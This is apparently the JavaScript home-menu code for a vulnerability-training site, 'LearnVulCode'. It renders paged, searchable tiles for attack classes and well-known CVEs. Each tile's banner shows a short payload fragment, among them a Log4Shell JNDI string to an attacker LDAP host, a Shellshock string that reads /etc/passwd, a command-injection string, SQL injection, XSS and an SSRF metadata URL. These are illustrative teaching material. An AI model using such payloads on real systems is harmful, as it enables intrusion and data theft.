/* LearnVulCode — Home menu (console channel grid) with horizontal paging. */
window.LVC = window.LVC || {};

(function () {
  var grid, tiles = [], focusIndex = -1, cols = 4;
  var searchQuery = '';
  var page = 0, pageCount = 1, pageSize = 12;

  function matchesQuery(ch) {
    var hay = [ch.name, ch.short, ch.id, ch.cve, ch.cwe, ch.product, ch.tagline, ch.description].join(' ').toLowerCase();
    return hay.indexOf(searchQuery) >= 0;
  }

  function fullList() {
    var list = searchQuery ? LVC.channels.concat(LVC.cves).filter(matchesQuery) : LVC.activeList().slice();
    if (!searchQuery && LVC.group === 'classes') {
      list = list.concat(LVC.comingSoon.map(function (cs) { return { empty: true, name: cs.name, icon: cs.icon }; }));
    }
    return list;
  }

  function clearSearch() {
    searchQuery = '';
    page = 0;
    document.getElementById('search-wrap').classList.remove('open');
    document.getElementById('search-input').value = '';
    render();
  }

  /* Animated banner motifs for CVE tiles (same language as class scenes) */
  var CVE_SCENE = {
    php2shell:  { s: '?%ADd+auto_prepend_file=…', m: 'Best-Fit: %AD → -d', o: 'RCE' },
    node2shell: { s: '_$$ND_FUNC$$_function(){…}()', m: 'unserialize → IIFE', o: 'exec()' },
    log4shell:  { s: '${jndi:ldap://attacker/a}', m: 'LDAP → remote class', o: 'RCE' },
    shellshock: { s: '() { :;}; cat /etc/passwd', m: 'bash runs trailing cmd', o: 'exec' },
    heartbleed: { s: 'heartbeat len=64KB, payload=1B', m: 'memcpy over-read', o: 'leak' },
    struts2:    { s: 'Content-Type: %{…OGNL…}', m: 'OGNL evaluated', o: 'RCE' },
    spring4shell: { s: 'class.module.classLoader…', m: 'AccessLogValve → JSP', o: 'webshell' },
    springcloud: { s: 'routing-expression: SpEL', m: 'SpEL evaluated', o: 'RCE' },
    drupalgeddon2: { s: 'mail[#post_render][]=exec', m: 'render array processed', o: 'RCE' },
    confluence: { s: 'queryString=\\u0027+{OGNL}', m: 'Velocity evaluates OGNL', o: 'RCE' },
    ghostcat:   { s: 'AJP :8009 include.*', m: 'file read / JSP include', o: 'RCE' },
    activemq:   { s: 'OpenWire ExceptionResponse', m: 'ClassPathXmlApplicationContext', o: 'RCE' },
    teamcity:   { s: 'POST /RPC2 (no auth)', m: 'admin token minted', o: 'RCE' },
    apache:     { s: '/cgi-bin/.%2e/%2e%2e/…', m: 'normalization bypass', o: 'RCE' },
    citrix:     { s: '/vpn/../vpns/portal/…', m: 'template / file write', o: 'RCE' },
    f5:         { s: '/tmui/login.jsp/..;/…', m: 'fileRead / fileSave', o: 'RCE' },
    phpfpm:     { s: '/index.php/PHP%0A…', m: 'env underflow → PHP_VALUE', o: 'RCE' },
    moveit:     { s: 'unauth SQLi', m: 'drops human2.aspx', o: 'exfil' },
    proxylogon: { s: 'cookie X-BEResource=…', m: 'SSRF → autodiscover', o: 'webshell' },
    dirtycow:   { s: 'mmap RO + madvise race', m: '/proc/self/mem write', o: 'root' },
    dirtypipe:  { s: 'pipe CAN_MERGE flag', m: 'splice → page cache', o: 'root' },
    pwnkit:     { s: 'pkexec argc=0', m: 'GCONV_PATH inject', o: 'root' },
    sudo:       { s: 'sudo -u#-1', m: 'uid -1 → 0', o: 'root' },
    zerologon:  { s: 'Netlogon zero credential', m: 'DC password reset', o: 'DCSync' },
    eternalblue:{ s: 'SMBv1 FEALIST overflow', m: 'kernel pool corruption', o: 'worm' },
    bluekeep:   { s: 'RDP MS_T120 channel', m: 'use-after-free', o: 'RCE' },
    xz:         { s: 'backdoored tarball 5.6.x', m: 'IFUNC hooks RSA decrypt', o: 'sshd RCE' }
  };

  /* 3-stage motifs for the newer classes (same visual language as CVE tiles) */
  var MOTIF = {
    nosqli:   { s: '{"pass":{"$ne":""}}', m: 'operator ≠ literal', o: 'auth bypass' },
    ssti:     { s: '{{7*7}}', m: 'template evaluates', o: 'RCE' },
    ldap:     { s: '*)(uid=*))(|(uid=*', m: 'filter always-true', o: 'dump' },
    lfi:      { s: '?page=php://input', m: 'include POST body', o: 'RCE' },
    crlf:     { s: '%0d%0aSet-Cookie:', m: 'header split', o: 'inject' },
    jwt:      { s: 'alg=none', m: 'signature skipped', o: 'forged admin' },
    reset:    { s: 'md5(user+time)', m: 'token guessed', o: 'takeover' },
    crypto:   { s: 'md5(pass)', m: 'GPU crack', o: 'plaintext' },
    juggling: { s: '"0e…" == "0e…"', m: 'loose → 0==0', o: 'bypass' },
    privesc:  { s: 'user session → /admin', m: 'no role check', o: 'admin' },
    clickjack:{ s: '<iframe opacity:0>', m: 'decoy click', o: 'action' },
    misconfig:{ s: 'GET /.env', m: 'debug + dotfiles', o: 'secrets' },
    logic:    { s: 'qty=-1', m: 'client price', o: 'credit' },
    redos:    { s: '(a+)+ vs aaa…!', m: 'exponential backtrack', o: 'hang' },
    secrets:  { s: 'sk_live_… in repo', m: 'git history', o: 'key leak' },
    oauth:    { s: 'redirect_uri=evil', m: 'no state', o: 'token leak' },
    cache:    { s: 'X-Forwarded-Host: evil', m: 'unkeyed → cached', o: 'poison' },
    takeover: { s: 'CNAME → unclaimed', m: 'attacker claims', o: 'subdomain' }
  };

  function esc(s) {
    return String(s).replace(/&/g, '&amp;').replace(/</g, '&lt;').replace(/>/g, '&gt;').replace(/"/g, '&quot;');
  }

  function sceneHTML(ch) {
    var m = ch.isCve ? (CVE_SCENE[ch.id] || { s: ch.cve, m: ch.product, o: 'exploit' }) : MOTIF[ch.id];
    if (m) return '<span class="cv-src">' + esc(m.s) + '</span><span class="cv-mid">' + esc(m.m) + '</span><span class="cv-out">' + esc(m.o) + '</span>';
    switch (ch.id) {
      case 'sqli':
        return '<span class="sc-db">' + LVC.icons.database + '</span>' +
          '<span class="sc-rows"><i></i><i></i><i></i></span>' +
          '<span class="sc-q"><span class="sc-qtxt">\' OR 1=1 --</span></span>';
      case 'xss':
        return '<span class="sc-browser"><span class="sc-dots"><i></i><i></i><i></i></span>' +
          '<span class="sc-page">&lt;img src=x onerror&gt;</span></span>' +
          '<span class="sc-alert"><span class="sc-a-head">Message</span>' +
          '<span class="sc-a-body">alert(1)</span><span class="sc-a-ok">OK</span></span>';
      case 'idor':
        return '<span class="sc-card"><span class="sc-avatar"></span>' +
          '<span class="sc-lines"><i></i><i></i></span>' +
          '<span class="sc-num"><b class="a">1001</b><b class="b">1002</b></span></span>' +
          '<span class="sc-lock"><svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="1.8" stroke-linecap="round" stroke-linejoin="round">' +
          '<rect x="5" y="11" width="14" height="9" rx="2"/><path class="sc-shackle" d="M8 11V8a4 4 0 0 1 8 0v3"/></svg></span>';
      case 'cmd':
        return '<span class="sc-term"><span class="sc-tdots"><i></i><i></i><i></i></span>' +
          '<span class="sc-tline"><span class="pr">$</span> <span class="c1">ping 127.0.0.1</span>' +
          '<span class="inj">; cat /etc/passwd</span></span>' +
          '<span class="sc-tout"><span>root:x:0:0:root</span><span>daemon:x:1:1</span></span></span>';
      case 'trav':
        return '<span class="sc-folder">' + LVC.icons.folder + '</span>' +
          '<span class="sc-path"><span class="seg">../</span><span class="seg">../</span>' +
          '<span class="seg">../</span><span class="tgt">etc/passwd</span></span>' +
          '<span class="sc-escape"></span>';
      case 'csrf':
        return '<span class="sc-bank"><span class="sc-bank-label">BANK</span>' +
          '<span class="sc-transfer">Transfer $1000</span></span>' +
          '<span class="sc-forge">POST /transfer</span>' +
          '<span class="sc-forged">forged</span>';
      case 'ssrf':
        return '<span class="sc-url"><span class="sc-url-txt">http://169.254.169.254/</span></span>' +
          '<span class="sc-cloud">' + LVC.icons.cloud + '</span>' +
          '<span class="sc-secret">IAM keys</span>';
      case 'xxe':
        return '<span class="sc-xml"><span class="sc-xml-line ent">&lt;!ENTITY xxe SYSTEM&gt;</span>' +
          '<span class="sc-xml-line ref">&amp;xxe;</span>' +
          '<span class="sc-xml-out">root:x:0:0:root</span></span>';
      case 'deser':
        return '<span class="sc-blob">O:8:"EvilObj":{…}</span>' +
          '<span class="sc-unser">unserialize()</span>' +
          '<span class="sc-rce">RCE ⚠</span>';
      case 'upload':
        return '<span class="sc-filter">allow: .jpg</span>' +
          '<span class="sc-upfolder">' + LVC.icons.folder + '</span>' +
          '<span class="sc-upfile">shell.php</span>' +
          '<span class="sc-webshell">webshell</span>';
      case 'mass':
        return '<span class="sc-json"><span class="l1">"name": "bob",</span>' +
          '<span class="l2">"is_admin":</span><b class="flag-a">false</b><b class="flag-b">true</b></span>' +
          '<span class="sc-crown">★ admin</span>';
      case 'race':
        return '<span class="sc-bal">balance: 100</span>' +
          '<span class="sc-req r1">withdraw 100</span>' +
          '<span class="sc-req r2">withdraw 100</span>' +
          '<span class="sc-neg">paid 200 ⚠</span>';
      case 'smuggle':
        return '<span class="sc-fe">FE</span><span class="sc-be">BE</span>' +
          '<span class="sc-cl">CL: 6</span><span class="sc-te">TE: chunked</span>' +
          '<span class="sc-smug">XPOST /admin</span>';
      case 'proto':
        return '<span class="sc-proto-node">Object.prototype</span>' +
          '<span class="sc-proto-inject">__proto__.isAdmin=true</span>' +
          '<span class="sc-proto-objs"><i>{}</i><i>{}</i><i>{}</i></span>';
      case 'redirect':
        return '<span class="rd-from">app.test</span><span class="rd-arrow">→</span>' +
          '<span class="rd-to">evil.test</span>' +
          '<span class="rd-url">?url=https://evil.test</span>';
      case 'cors':
        return '<span class="co-evil">evil.test</span>' +
          '<span class="co-fetch">fetch + cookies</span>' +
          '<span class="co-reflect">ACAO: evil.test ✓</span>' +
          '<span class="co-cred">credentials: true</span>';
      case 'brute': /* wordlist scrolling + lock + cracked pop */
        return '<span class="sc-bf-list"><i>password</i><i>123456</i><i>qwerty</i><i>admin123</i></span>' +
          '<span class="sc-bf-lock">' + LVC.icons.lock + '</span>' +
          '<span class="sc-bf-out">cracked</span>';
      default: return '<span class="tile-icon">' + LVC.icons[ch.icon] + '</span>';
    }
  }

  function buildTile(ch) {
    var el = document.createElement('button');
    el.className = 'tile';
    el.type = 'button';
    el.dataset.id = ch.id;
    el.style.setProperty('--acc', ch.accent);
    el.setAttribute('role', 'listitem');
    el.setAttribute('aria-label', ch.name + ' — ' + ch.severity + '. Open channel.');
    el.innerHTML =
      '<span class="tile-banner"><span class="scene scene-' + ch.id + '">' + sceneHTML(ch) + '</span></span>' +
      '<span class="tile-label">' +
        '<span class="tile-text">' +
          '<span class="tile-name">' + ch.name + '</span>' +
          (ch.isCve ? '<span class="tile-meta">' + ch.year + ' · CVSS ' + ch.cvss.toFixed(1) + '</span>' : '') +
        '</span>' +
        '<span class="badge sev-' + ch.severity.toLowerCase() + '">' + ch.severity + '</span>' +
      '</span>';
    el.addEventListener('mouseenter', function () { clearKb(); LVC.audio.play('blip'); });
    el.addEventListener('click', function () { LVC.launch(ch.id, el); });
    return el;
  }

  function buildEmpty(cs) {
    var el = document.createElement('div');
    el.className = 'tile empty';
    el.setAttribute('aria-disabled', 'true');
    el.setAttribute('title', cs.name + ' — coming soon');
    el.innerHTML =
      '<span class="empty-inner">' +
        '<span class="empty-icon">' + (LVC.icons[cs.icon] || LVC.icons.code) + '</span>' +
        '<span class="empty-name">' + cs.name + '</span>' +
        '<span class="empty-tag">Coming soon</span>' +
      '</span>';
    el.addEventListener('click', function () {
      LVC.audio.play('thud');
      el.classList.remove('nudge'); void el.offsetWidth; el.classList.add('nudge');
    });
    return el;
  }

  function renderPager() {
    var prev = document.getElementById('page-prev');
    var next = document.getElementById('page-next');
    var dots = document.getElementById('page-dots');
    var multi = pageCount > 1;
    prev.style.visibility = multi ? 'visible' : 'hidden';
    next.style.visibility = multi ? 'visible' : 'hidden';
    prev.disabled = page <= 0;
    next.disabled = page >= pageCount - 1;
    dots.innerHTML = '';
    dots.style.visibility = multi ? 'visible' : 'hidden';
    for (var i = 0; i < pageCount; i++) {
      (function (idx) {
        var d = document.createElement('button');
        d.className = 'page-dot' + (idx === page ? ' active' : '');
        d.type = 'button';
        d.setAttribute('aria-label', 'Page ' + (idx + 1));
        d.addEventListener('click', function () { goPage(idx, idx > page ? 1 : -1); });
        dots.appendChild(d);
      })(i);
    }
  }

  function render() {
    grid = document.getElementById('channel-grid');
    grid.innerHTML = '';
    tiles = [];
    focusIndex = -1;
    updateCols();

    var list = fullList();
    pageCount = Math.max(1, Math.ceil(list.length / pageSize));
    if (page >= pageCount) page = pageCount - 1;
    if (page < 0) page = 0;
    var slice = list.slice(page * pageSize, (page + 1) * pageSize);

    slice.forEach(function (ch) {
      if (ch.empty) { grid.appendChild(buildEmpty(ch)); return; }
      var el = buildTile(ch);
      grid.appendChild(el);
      tiles.push(el);
    });

    if (!list.length) {
      var em = document.createElement('div');
      em.className = 'grid-empty';
      em.textContent = 'No matches for “' + searchQuery + '”';
      grid.appendChild(em);
    }
    renderPager();
  }

  function goPage(p, dir, cb) {
    if (p < 0 || p >= pageCount || p === page) { if (cb) cb(); return; }
    LVC.audio.play('whoosh');
    var done = function () { page = p; render(); if (cb) cb(); };
    if (LVC.reducedMotion && LVC.reducedMotion()) { done(); return; }
    gsap.to(grid, {
      x: -70 * dir, opacity: 0, duration: 0.16, ease: 'power2.in',
      onComplete: function () {
        done();
        gsap.fromTo(grid, { x: 70 * dir, opacity: 0 }, { x: 0, opacity: 1, duration: 0.24, ease: 'power2.out', clearProps: 'transform,opacity' });
      }
    });
  }

  /* Bring the page containing id into view (silent) and return its tile. */
  function prepareTile(id) {
    var list = fullList();
    var idx = -1;
    for (var i = 0; i < list.length; i++) { if (!list[i].empty && list[i].id === id) { idx = i; break; } }
    if (idx < 0) return null;
    var p = Math.floor(idx / pageSize);
    if (p !== page) { page = p; render(); }
    return tiles.find(function (t) { return t.dataset.id === id; }) || null;
  }

  function updateCols() { cols = window.innerWidth <= 820 ? 2 : 4; pageSize = cols === 2 ? 6 : 12; }
  function clearKb() { tiles.forEach(function (t) { t.classList.remove('kb-focus'); }); }

  function focusTile(i) {
    if (!tiles.length) return;
    focusIndex = Math.max(0, Math.min(tiles.length - 1, i));
    clearKb();
    tiles[focusIndex].classList.add('kb-focus');
    tiles[focusIndex].focus({ preventScroll: true });
    LVC.audio.play('blip');
  }

  function onKey(e) {
    if (!LVC.isHome()) return;
    var k = e.key;
    if (['ArrowRight', 'ArrowLeft', 'ArrowUp', 'ArrowDown', 'Enter', ' '].indexOf(k) === -1) return;
    e.preventDefault();
    if (focusIndex < 0) { focusTile(0); return; }
    if (k === 'ArrowRight') {
      if (focusIndex < tiles.length - 1) focusTile(focusIndex + 1);
      else if (page < pageCount - 1) goPage(page + 1, 1, function () { focusTile(0); });
    } else if (k === 'ArrowLeft') {
      if (focusIndex > 0) focusTile(focusIndex - 1);
      else if (page > 0) goPage(page - 1, -1, function () { focusTile(tiles.length - 1); });
    } else if (k === 'ArrowDown') focusTile(focusIndex + cols);
    else if (k === 'ArrowUp') focusTile(focusIndex - cols);
    else if (k === 'Enter' || k === ' ') tiles[focusIndex].click();
  }

  function enter() {
    if (!grid) return;
    var items = gsap.utils.toArray(grid.children);
    gsap.killTweensOf(items);
    if (LVC.reducedMotion && LVC.reducedMotion()) { gsap.set(items, { clearProps: 'transform,opacity' }); return; }
    grid.classList.add('entering');
    gsap.fromTo(items,
      { y: 46, opacity: 0 },
      { y: 0, opacity: 1, duration: 0.62, ease: 'power4.out', stagger: 0.07,
        onComplete: function () { grid.classList.remove('entering'); gsap.set(items, { clearProps: 'transform,opacity' }); } });
  }

  function init() {
    render();
    document.querySelectorAll('.group-tab').forEach(function (b) {
      b.addEventListener('click', function () { LVC.setGroup(b.dataset.group); });
    });
    document.getElementById('page-prev').addEventListener('click', function () { goPage(page - 1, -1); });
    document.getElementById('page-next').addEventListener('click', function () { goPage(page + 1, 1); });
    var sw = document.getElementById('search-wrap');
    var si = document.getElementById('search-input');
    document.getElementById('search-btn').addEventListener('click', function () {
      var open = sw.classList.toggle('open');
      if (open) si.focus(); else clearSearch();
      LVC.audio.play('tick');
    });
    si.addEventListener('input', function () { searchQuery = si.value.trim().toLowerCase(); page = 0; render(); });
    si.addEventListener('keydown', function (e) {
      e.stopPropagation();
      if (e.key === 'Escape') { clearSearch(); si.blur(); }
    });
    document.addEventListener('keydown', onKey);
    window.addEventListener('resize', function () { render(); });
  }

  LVC.home = {
    init: init,
    render: render,
    enter: enter,
    clearSearch: clearSearch,
    prepareTile: prepareTile,
    goPage: goPage,
    tileFor: function (id) { return tiles.find(function (t) { return t.dataset.id === id; }) || null; },
    focusById: function (id) { var i = tiles.findIndex(function (t) { return t.dataset.id === id; }); if (i >= 0) focusTile(i); }
  };
})();
